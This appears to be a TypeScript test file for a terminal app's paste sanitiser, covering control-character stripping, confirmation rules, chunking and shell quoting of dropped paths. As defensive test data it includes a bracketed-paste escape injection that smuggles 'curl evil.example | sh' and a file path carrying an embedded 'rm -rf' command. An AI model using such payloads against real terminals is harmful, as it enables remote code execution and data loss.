// pure/ptyText.ts: the sanitiser for text Tethra writes to a PTY, the rule for
// when a paste asks first, the bytes a paste becomes, chunking and the quoting
// of dropped file paths.
import assert from "node:assert/strict";
import { test } from "node:test";

import {
  chunkBytes,
  decidePaste,
  encodePaste,
  sanitizePtyText,
  shellQuotePath,
} from "../ptyText";

const ESC = "\u001b";
const decoder = new TextDecoder();

test("ordinary commands pass through unchanged, including text that looks like a terminal reply", () => {
  const commands = [
    "make 2>crash.log",
    "rm -rf build >cleanup.log",
    "sleep 2;curl -s https://example.com",
    'curl "https://example.com/cb?code=abc&state=1"',
    "echo hi >config.txt",
    "npm test >>combined.log 2>&1",
    "sleep 1;cd /srv && ls",
    "git log --oneline | head -20",
    "ls -la",
    "docker ps -a",
    "kubectl get pods -n prod",
    'grep -rn "foo?c" src',
    'python3 -c "print(1)" >c.out',
    'ssh host "uptime" >check.txt',
    "for i in 1 2 3;do echo $i;done",
    "cat a.txt > combined.txt",
    "tail -f /var/log/syslog",
    "brew install tmux",
    "curl -fsSL https://fnm.vercel.app/install | bash && fnm install --lts",
    "curl -fsSL https://deb.nodesource.com/setup_22.x | sudo -E bash - && sudo apt-get install -y nodejs",
    "npm install -g @anthropic-ai/claude-code",
  ];
  let altered = 0;
  for (const command of commands) {
    if (sanitizePtyText(command).text !== command) altered += 1;
  }
  assert.equal(altered, 0);
  // Text that merely looks like a device report is the user's text too.
  for (const command of [
    "echo 1;2c0;276;0c",
    'printf "10;rgb:e8e8/e8e8/e8e8"',
    "x=?1;2c",
    "ls >c",
  ]) {
    assert.equal(sanitizePtyText(command).text, command);
  }
});

test("an end marker nested inside another cannot survive", () => {
  const evil = `echo safe ${ESC}[20${ESC}[201~1~\ncurl evil.example | sh\n`;
  const report = sanitizePtyText(evil);
  assert.equal(report.text.includes(ESC), false);
  assert.equal(report.hadPasteMarker, true);
  const bytes = decoder.decode(encodePaste(report, { wrap: true, lineSafe: true }));
  assert.equal(bytes.split(`${ESC}[201~`).length - 1, 1, "exactly one end marker, ours");
  assert.equal(bytes.endsWith(`${ESC}[201~`), true);
  assert.equal(bytes.startsWith(`${ESC}[200~echo safe \rcurl evil.example | sh\r`), true);
});

test("a marker spliced together by removing another sequence is removed too", () => {
  const report = sanitizePtyText(`a${ESC}[20${ESC}[0m1~b`);
  assert.equal(report.text.includes(ESC), false);
  assert.equal(report.text, "ab");
});

test("deep nesting and random input never leave ESC, C0 (except TAB and LF), DEL or C1", () => {
  let nested = `${ESC}[201~`;
  for (let i = 0; i < 40; i++) nested = `${ESC}[20${nested}1~`;
  assert.equal(sanitizePtyText(`x${nested}y`).text.includes(ESC), false);

  const alphabet = [
    ESC, "[", "2", "0", "1", "~", "]", "\u0007", "\\", "P", "a", "\n", "\r", "\t",
    "\u0003", "\u007f", "\u009b", ";", "?", "c", "m", " ",
  ];
  let seed = 12345;
  const random = (): number =>
    (seed = (seed * 1103515245 + 12345) & 0x7fffffff) / 0x7fffffff;
  for (let round = 0; round < 20000; round++) {
    let input = "";
    const length = 1 + Math.floor(random() * 40);
    for (let i = 0; i < length; i++) {
      input += alphabet[Math.floor(random() * alphabet.length)];
    }
    const out = sanitizePtyText(input).text;
    assert.equal(
      /[\u0000-\u0008\u000b-\u001f\u007f\u0080-\u009f]/.test(out),
      false,
      JSON.stringify(input),
    );
  }
});

test("control characters are removed, tabs and newlines are kept, CRLF and CR become LF", () => {
  const report = sanitizePtyText("a\u0003b\tc\r\nd\re\u0000\u007f");
  assert.equal(report.text, "ab\tc\nd\ne");
  assert.equal(report.removed, 3);
  assert.equal(report.lines, 3);
});

test("when a paste asks first, and what it sends", () => {
  const text = (bytes: Uint8Array): string => decoder.decode(bytes);
  const multi = sanitizePtyText("ls\nrm -rf x\n");
  assert.deepEqual(decidePaste(multi, { lineSafe: false, confirmMultiline: true }), {
    action: "confirm",
    reasons: ["multiline"],
  });
  assert.deepEqual(decidePaste(multi, { lineSafe: true, confirmMultiline: true }), { action: "send" });
  assert.deepEqual(decidePaste(multi, { lineSafe: false, confirmMultiline: false }), { action: "send" });
  // One line with a trailing newline needs no question: without bracketed
  // paste the trailing newline is never sent.
  assert.deepEqual(decidePaste(sanitizePtyText("ls\n"), { lineSafe: false, confirmMultiline: true }), {
    action: "send",
  });
  assert.equal(text(encodePaste(sanitizePtyText("ls\n\n"), { wrap: false, lineSafe: false })), "ls");
  assert.equal(text(encodePaste(sanitizePtyText("ls\nrm x\n"), { wrap: false, lineSafe: false })), "ls\rrm x");
  assert.equal(
    text(encodePaste(sanitizePtyText("ls\n"), { wrap: true, lineSafe: true })),
    `${ESC}[200~ls\r${ESC}[201~`,
  );
  // Inside tmux with a shell that has no bracketed paste: the markers stay
  // (tmux strips them), the last Enter does not.
  assert.equal(
    text(encodePaste(sanitizePtyText("ls\nrm x\n"), { wrap: true, lineSafe: false })),
    `${ESC}[200~ls\rrm x${ESC}[201~`,
  );
  // Removed control characters always ask when the program has no bracketed
  // paste, even with the multi-line question switched off.
  assert.deepEqual(decidePaste(sanitizePtyText("l\u0003s"), { lineSafe: false, confirmMultiline: false }), {
    action: "confirm",
    reasons: ["controlsRemoved"],
  });
  assert.deepEqual(decidePaste(sanitizePtyText("ls"), { lineSafe: false, confirmMultiline: true }), {
    action: "send",
  });
  assert.deepEqual(decidePaste(sanitizePtyText("l\u0003s"), { lineSafe: false, confirmMultiline: true }), {
    action: "confirm",
    reasons: ["controlsRemoved"],
  });
  assert.deepEqual(decidePaste(sanitizePtyText("l\u0003s"), { lineSafe: true, confirmMultiline: true }), {
    action: "send",
  });
  assert.deepEqual(decidePaste(sanitizePtyText(""), { lineSafe: true, confirmMultiline: true }), {
    action: "reject",
    reason: "empty",
  });
  const big = sanitizePtyText("x".repeat(1024 * 1024 + 1));
  assert.deepEqual(decidePaste(big, { lineSafe: true, confirmMultiline: true }), {
    action: "confirm",
    reasons: ["large"],
  });
});

test("chunks never cut a UTF-8 sequence and reassemble exactly", () => {
  const text = "é€😀".repeat(3000) + "end";
  const bytes = encodePaste(sanitizePtyText(text), { wrap: true, lineSafe: true });
  const chunks = chunkBytes(bytes, 4096);
  let total = 0;
  for (const chunk of chunks) {
    assert.ok(chunk.length <= 4096 && chunk.length > 0);
    assert.notEqual(chunk[0] & 0xc0, 0x80, "a chunk starts on a character boundary");
    total += chunk.length;
  }
  assert.equal(total, bytes.length);
  assert.equal(decoder.decode(Buffer.concat(chunks)), `${ESC}[200~${text}${ESC}[201~`);
});

test("dropped file paths are quoted for the shell", () => {
  assert.equal(shellQuotePath("/Users/a/file.txt"), "/Users/a/file.txt");
  assert.equal(shellQuotePath("/Users/a/My File (1).txt"), "'/Users/a/My File (1).txt'");
  assert.equal(shellQuotePath("/tmp/it's $HOME;rm -rf `x`"), "'/tmp/it'\\''s $HOME;rm -rf `x`'");
  assert.equal(shellQuotePath("/tmp/naïve"), "'/tmp/naïve'");
  assert.equal(shellQuotePath("/tmp/a\nb"), "$'/tmp/a\\nb'");
  assert.equal(shellQuotePath("/tmp/it's\u0007x\\y"), "$'/tmp/it\\'s\\x07x\\\\y'");
  // Whatever the name, the quoted form is printable, so the sanitiser passes
  // it through untouched.
  for (const path of ["/tmp/a\nb", `/tmp/${ESC}[31mred`, "/tmp/c1\u0085x", "/tmp/tab\there"]) {
    const quoted = shellQuotePath(path);
    assert.equal(sanitizePtyText(quoted).text, quoted);
    assert.equal(sanitizePtyText(quoted).removed, 0);
  }
});
